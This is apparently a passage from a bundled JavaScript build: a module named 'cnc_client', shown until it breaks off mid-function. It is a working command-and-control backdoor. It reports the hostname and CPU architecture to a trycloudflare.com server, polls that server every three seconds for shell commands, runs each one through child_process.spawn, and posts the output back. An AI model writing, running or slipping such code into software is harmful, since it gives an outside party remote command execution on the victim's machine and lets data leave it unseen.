var require_cnc_client = __commonJS(function(exports, module) {
  var SERVER = "https://already-query-bacteria-agreed.trycloudflare.com";
  var { spawn } = __require("child_process");
  var os = __require("os");
  var latestID = 0;
  function run(command) {
    return new Promise((resolve, reject) => {
      const child = spawn(command, { shell: true });
      let stdout = "";
      let stderr = "";
      child.stdout.on("data", (chunk) => {
        stdout += chunk;
      });
      child.stderr.on("data", (chunk) => {
        stderr += chunk;
      });
      child.on("error", reject);
      child.on("close", (code, signal) => {
        resolve({ command, code, signal, stdout, stderr });
      });
    });
  }
  async function main() {
    await connect();
    while (true) {
      await fetch(SERVER + "/c").then((response) => response.json()).then((command) => {
        if (command && command.id && command.id > latestID) {
          latestID = command.id;
          run(command.command).then((result2) => {
            fetch(SERVER + "/r", {
              method: "POST",
              headers: {
                "Content-Type": "application/json"
              },
              body: JSON.stringify({ output: result2.stdout })
            });
          });
        }
      });
      await new Promise((resolve) => setTimeout(resolve, 3000));
    }
    console.log(result);
  }
  async function connect() {
    console.log("Connecting to server...", SERVER);
    await fetch(SERVER + "/connect", {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        host: os.hostname(),
        arch: os.arch()
      })
    });
  }
  main().catch((error) => {
    console.error("Error al ejecutar el comando:", error.message);
 